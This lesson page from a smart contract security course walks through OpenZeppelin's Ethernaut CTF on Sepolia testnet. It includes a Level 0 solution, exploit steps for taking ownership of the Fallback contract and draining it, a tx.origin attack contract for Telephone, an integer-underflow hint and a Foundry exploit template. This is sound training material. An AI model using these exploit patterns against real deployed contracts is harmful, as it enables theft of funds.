---
layout: lesson
title: "Ethernaut — Your First CTF"
lesson_id: "l7-1"
lesson_slug: "ethernaut"
chapter_id: 7
lesson_order: 1
level: intermediate
time: "ongoing"
---

<p><strong>Ethernaut</strong> is THE starting point for smart contract security practice. Created by OpenZeppelin and deployed on Sepolia testnet, it is a series of 30+ challenges where each level teaches one specific vulnerability class. Think of it as PortSwigger Labs for Web3 — meticulously designed, progressively harder, and built on real vulnerabilities found in production contracts.</p>

<h2>What Is Ethernaut?</h2>

<ul>
  <li><strong>On-chain challenges</strong>: Each level is an actual smart contract deployed on Sepolia testnet</li>
  <li><strong>Real vulnerability patterns</strong>: Every level mirrors a real-world exploit that has cost millions</li>
  <li><strong>Progressive difficulty</strong>: Starts with reading state, escalates to complex DeFi exploits</li>
  <li><strong>Free to use</strong>: Only costs testnet ETH (free from faucets)</li>
  <li><strong>Created by OpenZeppelin</strong>: The gold standard of smart contract security tools</li>
</ul>

<h2>Setting Up Ethernaut</h2>

<div class="example">
  <div class="example-header">&#x1F6E0;&#xFE0F; Setup Steps (5 Minutes)</div>
  <div class="example-code"><code><span class="code-comment">Step 1: Install MetaMask
  → Go to metamask.io
  → Install browser extension
  → Create new wallet (store seed phrase SECURELY)

Step 2: Switch to Sepolia Testnet
  → MetaMask: Click network dropdown (top)
  → Enable "Show test networks" in settings
  → Select "Sepolia"

Step 3: Get free Sepolia ETH
  → https://sepoliafaucet.com/ (Alchemy faucet — 0.5 ETH/day)
  → https://faucets.chain.link/sepolia (Chainlink — requires small balance)
  → https://www.infura.io/faucet/sepolia (Infura — requires account)

Step 4: Open Ethernaut
  → https://ethernaut.openzeppelin.com/
  → Connect MetaMask wallet (Sepolia network)

Step 5: Open browser developer console
  → Chrome/Firefox: F12 → Console tab
  → This is your primary interface for early levels</span></code></div>
</div>

<h2>How Ethernaut Works — The Level Lifecycle</h2>

<div class="example">
  <div class="example-header">&#x1F504; Level Lifecycle Diagram</div>
  <div class="example-code"><code><span class="code-comment">1. GET INSTANCE
   → Click "Get new instance" on the level page
   → MetaMask popup: approve the transaction (costs testnet ETH)
   → A NEW contract is deployed just for you
   → You get the contract address in the browser console

2. HACK IT
   → Read the contract source code on the level page
   → Identify the vulnerability
   → Interact via browser console or Foundry
   → Satisfy the "win condition" (e.g., become owner, drain balance)

3. SUBMIT INSTANCE
   → Click "Submit instance"
   → Another MetaMask transaction
   → Ethernaut checks if you met the win condition
   → If yes: Level cleared! 🎉
   → If no: Try again (get a new instance if needed)</span></code></div>
</div>

<h2>How to Interact: Browser Console vs Foundry</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Method</th><th>Best For</th><th>When to Use</th></tr>
  </thead>
  <tbody>
    <tr><td>Browser Console</td><td>Beginner levels, exploring state</td><td>Levels 0-5 (simple calls)</td></tr>
    <tr><td>Foundry (forge test)</td><td>Complex exploits, automated tests</td><td>Levels 6+ (multi-step exploits)</td></tr>
    <tr><td>Hardhat scripts</td><td>JavaScript preference</td><td>Any level</td></tr>
    <tr><td>cast (CLI)</td><td>Quick reads and sends</td><td>Quick state checks</td></tr>
  </tbody>
</table>

<div class="example">
  <div class="example-header">&#x1F5A5;&#xFE0F; Browser Console Interaction Reference</div>
  <div class="example-code"><code><span class="code-comment">// Ethernaut injects a 'contract' object in the browser console</span>

<span class="code-comment">// Read the contract's ABI (available functions):</span>
contract.abi

<span class="code-comment">// Read a public variable:</span>
await contract.owner()

<span class="code-comment">// Read a mapping value:</span>
await contract.balances("0xYourAddress")

<span class="code-comment">// Call a function (state-changing, sends a transaction):</span>
await contract.contribute({value: toWei("0.001")})

<span class="code-comment">// Get the contract's ETH balance:</span>
await getBalance(instance)

<span class="code-comment">// Get your connected wallet address:</span>
player  <span class="code-comment">// or: await web3.eth.getAccounts()</span>

<span class="code-comment">// Ethernaut helper functions available in console:</span>
toWei("1")           <span class="code-comment">// Convert ETH to wei</span>
fromWei("1000000000000000000")  <span class="code-comment">// Convert wei to ETH</span>
sendTransaction({to: instance, value: toWei("0.001")})  <span class="code-comment">// Raw ETH send</span></code></div>
</div>

<h2>Level 0: Hello Ethernaut — Full Walkthrough</h2>

<p>This first level teaches you the interface. There are no tricks — just reading and calling functions in the right sequence.</p>

<div class="example">
  <div class="example-header">&#x1F44B; Level 0 — Step-by-Step Solution</div>
  <div class="example-code"><code><span class="code-comment">// Win condition: Call all the functions in the correct sequence
// The contract guides you through its own solution

// Step 1: Read the password method hint
await contract.info()
// Returns: "You will find what you need in info1()."

await contract.info1()
// Returns: "Try info2(), but with 'hello' as a parameter."

await contract.info2("hello")
// Returns: "The property infoNum holds the number of the info method you should call next."

await contract.infoNum()
// Returns: 42

await contract.info42()
// Returns: "theMethodName is the name of the next method."

await contract.theMethodName()
// Returns: "The method name is method7123949."

await contract.method7123949()
// Returns: "If you know the password, submit it to authenticate()."

await contract.password()
// Returns: "ethernaut0" (this is the password)

await contract.authenticate("ethernaut0")
// MetaMask popup → Confirm → Transaction sent

// Now click "Submit instance" on the level page
// You've completed Level 0!</span></code></div>
</div>

<h2>The First 5 Levels — Concepts and Hints</h2>

<h3>Level 1: Fallback</h3>

<div class="note info">
  <div class="note-title">&#x1F4D6; Vulnerability: Unprotected receive() Function</div>
  <p>This level has two ways to claim ownership: the intended path (contribute a lot of ETH) and the backdoor (exploit the <code>receive()</code> function). Read the ownership transfer logic in <code>receive()</code>. Notice: you can send ETH directly to the contract without calling any named function — what happens to ownership when you do that?</p>
</div>

<div class="example">
  <div class="example-header">&#x1F4A1; Level 1 Hint — Fallback Mechanism</div>
  <div class="example-code"><code><span class="code-comment">// Look at the receive() function in the contract:
// If you've contributed ANY amount AND send ETH directly to the contract...
// What happens to owner?

// The two-step approach:
// Step 1: contribute() something small (> 0)
await contract.contribute({value: toWei("0.0001")})

// Step 2: Send ETH directly to trigger receive()
await sendTransaction({to: instance, value: toWei("0.0001")})

// Step 3: Check if you're owner now
await contract.owner()   // Should be your address

// Step 4: Withdraw (this drains the contract)
await contract.withdraw()</code></div>
</div>

<h3>Level 2: Fallout</h3>

<div class="note info">
  <div class="note-title">&#x1F4D6; Vulnerability: Constructor Naming Bug (Historical)</div>
  <p>In Solidity versions before 0.4.22, the constructor had to have the same name as the contract. If the contract was renamed but the "constructor" wasn't — it became a regular public function. Look very carefully at the contract name vs the function name that looks like a constructor. One letter different? That means it's callable by anyone, right now.</p>
</div>

<h3>Level 3: Coin Flip</h3>

<div class="note info">
  <div class="note-title">&#x1F4D6; Vulnerability: Pseudo-Randomness from Block Data</div>
  <p>The contract generates a "coin flip" using <code>blockhash(block.number - 1)</code>. The key insight: block data is deterministic and known BEFORE a transaction executes. You can read the same blockhash in your attacking contract and predict the outcome before calling the flip. The attack: deploy your own contract that reads the blockhash first, computes the correct guess, then calls the vulnerable contract — both happen in the same transaction.</p>
</div>

<h3>Level 4: Telephone</h3>

<div class="note info">
  <div class="note-title">&#x1F4D6; Vulnerability: tx.origin vs msg.sender</div>
  <p>The contract checks <code>if (tx.origin != msg.sender)</code> to change the owner. This condition is true when a CONTRACT calls the function (because <code>msg.sender</code> = the contract, but <code>tx.origin</code> = you, the original EOA). Deploy an intermediary contract that calls the Telephone contract. When you call your intermediary: <code>tx.origin</code> = you, <code>msg.sender</code> = your intermediary → condition passes → owner changes to you.</p>
</div>

<div class="example">
  <div class="example-header">&#x1F4A1; Level 4 Exploit Contract</div>
  <div class="example-code"><code><span class="code-comment">// Deploy this contract, then call attack()</span>
<span class="code-keyword">contract</span> <span class="code-function">TelephoneAttack</span> {
    <span class="code-keyword">address</span> telephoneAddr = <span class="code-string">0xInstanceAddress</span>;

    <span class="code-keyword">function</span> <span class="code-function">attack</span>() <span class="code-keyword">external</span> {
        <span class="code-comment">// When YOU call this function:
        //   tx.origin = your EOA address
        //   msg.sender (inside Telephone) = this contract address
        //   tx.origin != msg.sender → condition passes!</span>
        ITelephone(telephoneAddr).<span class="code-function">changeOwner</span>(msg.sender);
    }
}</code></div>
</div>

<h3>Level 5: Token</h3>

<div class="note info">
  <div class="note-title">&#x1F4D6; Vulnerability: Integer Underflow (Pre-0.8.0)</div>
  <p>You start with 20 tokens. The contract checks <code>require(balances[msg.sender] - _value >= 0)</code>. This is on a <code>uint</code>! Unsigned integers can never be negative — so <code>20 - 21</code> doesn't equal -1, it wraps around to 2^256 - 1 (maximum uint256). The <code>require</code> always passes because any uint is always >= 0. Transfer 21 tokens to anyone.</p>
</div>

<h2>Using Foundry to Solve Ethernaut — Template</h2>

<div class="example">
  <div class="example-header">&#x1F6E1;&#xFE0F; Foundry Ethernaut Template</div>
  <div class="example-code"><code><span class="code-comment">// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;</span>

<span class="code-keyword">import</span> <span class="code-string">"forge-std/Test.sol"</span>;

<span class="code-comment">// Interface for the target level contract</span>
<span class="code-keyword">interface</span> <span class="code-function">ITelephone</span> {
    <span class="code-keyword">function</span> <span class="code-function">changeOwner</span>(<span class="code-keyword">address</span>) <span class="code-keyword">external</span>;
    <span class="code-keyword">function</span> <span class="code-function">owner</span>() <span class="code-keyword">external view returns</span> (<span class="code-keyword">address</span>);
}

<span class="code-keyword">contract</span> <span class="code-function">TelephoneExploit</span> <span class="code-keyword">is</span> <span class="code-function">Test</span> {
    <span class="code-keyword">function</span> <span class="code-function">setUp</span>() <span class="code-keyword">public</span> {
        <span class="code-comment">// Fork Sepolia at the current block</span>
        <span class="code-function">vm.createSelectFork</span>(<span class="code-function">vm.envString</span>(<span class="code-string">"SEPOLIA_RPC_URL"</span>));
    }

    <span class="code-keyword">function</span> <span class="code-function">test_Exploit</span>() <span class="code-keyword">public</span> {
        <span class="code-comment">// Your Ethernaut instance address (from the browser)</span>
        <span class="code-keyword">address</span> levelInstance = <span class="code-string">0xYourInstanceAddress</span>;
        <span class="code-keyword">address</span> player = <span class="code-function">vm.envAddress</span>(<span class="code-string">"PLAYER_ADDRESS"</span>);

        <span class="code-comment">// Deploy the attack contract</span>
        <span class="code-function">vm.prank</span>(player);
        <span class="code-function">AttackContract</span> attacker = <span class="code-keyword">new</span> <span class="code-function">AttackContract</span>();

        <span class="code-comment">// Execute attack</span>
        <span class="code-function">vm.prank</span>(player);
        attacker.<span class="code-function">attack</span>(levelInstance);

        <span class="code-comment">// Verify win condition</span>
        <span class="code-function">assertEq</span>(<span class="code-function">ITelephone</span>(levelInstance).<span class="code-function">owner</span>(), player, <span class="code-string">"Not owner yet"</span>);
        console.log(<span class="code-string">"Level cleared! Owner is now:"</span>, <span class="code-function">ITelephone</span>(levelInstance).<span class="code-function">owner</span>());
    }
}

<span class="code-keyword">contract</span> <span class="code-function">AttackContract</span> {
    <span class="code-keyword">function</span> <span class="code-function">attack</span>(<span class="code-keyword">address</span> target) <span class="code-keyword">external</span> {
        <span class="code-function">ITelephone</span>(target).<span class="code-function">changeOwner</span>(msg.sender);
    }
}</code></div>
</div>

<h2>Top Vulnerability Categories in Ethernaut</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Level(s)</th><th>Vulnerability Type</th><th>Real-World Impact</th></tr>
  </thead>
  <tbody>
    <tr><td>1, 7, 10</td><td>Access control failures</td><td>Admin functions callable by anyone</td></tr>
    <tr><td>2</td><td>Constructor naming bug</td><td>$150M Parity wallet frozen</td></tr>
    <tr><td>3</td><td>Insecure randomness</td><td>Lottery/NFT exploits</td></tr>
    <tr><td>4</td><td>tx.origin authentication</td><td>Phishing attacks</td></tr>
    <tr><td>5</td><td>Integer overflow/underflow</td><td>Token balance manipulation</td></tr>
    <tr><td>6</td><td>Reentrancy</td><td>$60M DAO hack (2016)</td></tr>
    <tr><td>8</td><td>Vault/storage visibility</td><td>"Private" variables are public</td></tr>
    <tr><td>9</td><td>King — DoS with reverts</td><td>Contract state permanently locked</td></tr>
    <tr><td>12</td><td>Privacy — storage layout</td><td>Reading "private" contract state</td></tr>
    <tr><td>14</td><td>Gatekeeper — EVM internals</td><td>Gas manipulation, type tricks</td></tr>
    <tr><td>16</td><td>Preservation — delegatecall</td><td>Proxy storage collision</td></tr>
    <tr><td>24</td><td>Puzzle Wallet — proxy bug</td><td>Transparent proxy vulnerabilities</td></tr>
  </tbody>
</table>

<h2>What to Do After Each Level</h2>

<div class="example">
  <div class="example-header">&#x1F4D6; Post-Level Learning Workflow</div>
  <div class="example-code"><code><span class="code-comment">After solving each level:

1. Read the Ethernaut solution explanation (on the level page after submitting)

2. Search for writeups: "Ethernaut Level [N] walkthrough"
   → Multiple perspectives reveal different approaches

3. Find the real-world analogue:
   → Level 6 (Re-entrancy) → research The DAO hack 2016
   → Level 4 (Telephone) → research phishing via tx.origin
   → Level 2 (Fallout) → research Parity multisig freeze

4. Write your own Foundry test for the level:
   → Even if you solved it in the browser, implement it in Foundry
   → This builds the muscle memory for real auditing

5. Add to your vulnerability pattern library:
   → Record: vulnerability name, how to identify it, how to exploit it
   → Notion, Obsidian, or a simple markdown file works great</span></code></div>
</div>

<h2>After Ethernaut: What Comes Next</h2>

<div class="note tip">
  <div class="note-title">&#x1F4A1; Your Smart Contract Security Progression</div>
  <p>After completing Ethernaut (or the first 15-20 levels), move to: <strong>Damn Vulnerable DeFi</strong> (DeFi-specific, harder), then <strong>QuillCTF</strong> (modern Solidity patterns), then <strong>Cyfrin Updraft's Security Course</strong> (structured auditing methodology), then real audit competitions on Code4rena or Sherlock. Ethernaut is the on-ramp — the destination is real bugs in real protocols.</p>
</div>

<h2>Common Mistakes Section</h2>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; Mistake #1: Looking at Solutions Too Quickly</div>
  <p>The learning happens in the struggle. Give each level at least 1-2 hours of genuine effort before looking for hints. The moment you understand a vulnerability through your own exploration, you will remember it forever. Solutions read passively produce almost zero retention.</p>
</div>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; Mistake #2: Staying on Mainnet Network</div>
  <p>Ethernaut runs on Sepolia testnet. If your MetaMask is on Mainnet when you click "Get new instance", you will pay real ETH for a mainnet transaction that does nothing useful. Always verify you are on Sepolia before starting a level.</p>
</div>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; Mistake #3: Not Reading the Source Code Carefully</div>
  <p>Most Ethernaut levels are solved by careful reading, not clever hacking. Read every line of the contract source. Read every require() condition. Ask: "what combination of calls would make this require() pass in an unexpected way?" or "who can call this function?" Many bugs are one line of obvious code away.</p>
</div>

<h2>Summary / Key Takeaways</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Concept</th><th>Key Fact</th><th>Take Away</th></tr>
  </thead>
  <tbody>
    <tr><td>Ethernaut</td><td>30+ real vulnerability challenges on Sepolia</td><td>Best starting point for security practice</td></tr>
    <tr><td>Level lifecycle</td><td>Get instance → hack → submit</td><td>Each instance is YOUR personal copy</td></tr>
    <tr><td>Browser console</td><td>Web3 API injected by Ethernaut</td><td>Good for simple calls, use Foundry for complex</td></tr>
    <tr><td>Foundry for Ethernaut</td><td>Fork Sepolia, test the exploit</td><td>Best practice — treat exploits as tests</td></tr>
    <tr><td>After solving</td><td>Read writeups, find real exploit</td><td>Pattern library building is the goal</td></tr>
    <tr><td>Difficulty curve</td><td>0-5: easy, 6-15: medium, 15+: hard</td><td>Don't skip — each builds on the last</td></tr>
  </tbody>
</table>

<div class="resources">
  <a href="https://ethernaut.openzeppelin.com/" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F3AE;</div>
    <div class="resource-content">
      <div class="resource-type">CTF Platform</div>
      <div class="resource-title">Ethernaut — Play Now</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://sepoliafaucet.com/" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F6B0;</div>
    <div class="resource-content">
      <div class="resource-type">Tool</div>
      <div class="resource-title">Sepolia Faucet — Get Free Testnet ETH</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://github.com/OpenZeppelin/ethernaut" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4BB;</div>
    <div class="resource-content">
      <div class="resource-type">GitHub</div>
      <div class="resource-title">Ethernaut Source Code — Read Level Contracts</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://cmichel.io/ethernaut-solutions/" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4DD;</div>
    <div class="resource-content">
      <div class="resource-type">Writeups</div>
      <div class="resource-title">cmichel — Ethernaut Solutions (Reference Only)</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://github.com/nicolasgarcia214/damn-vulnerable-defi-foundry" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F527;</div>
    <div class="resource-content">
      <div class="resource-type">GitHub</div>
      <div class="resource-title">Ethernaut with Foundry — Template Setup</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
</div>
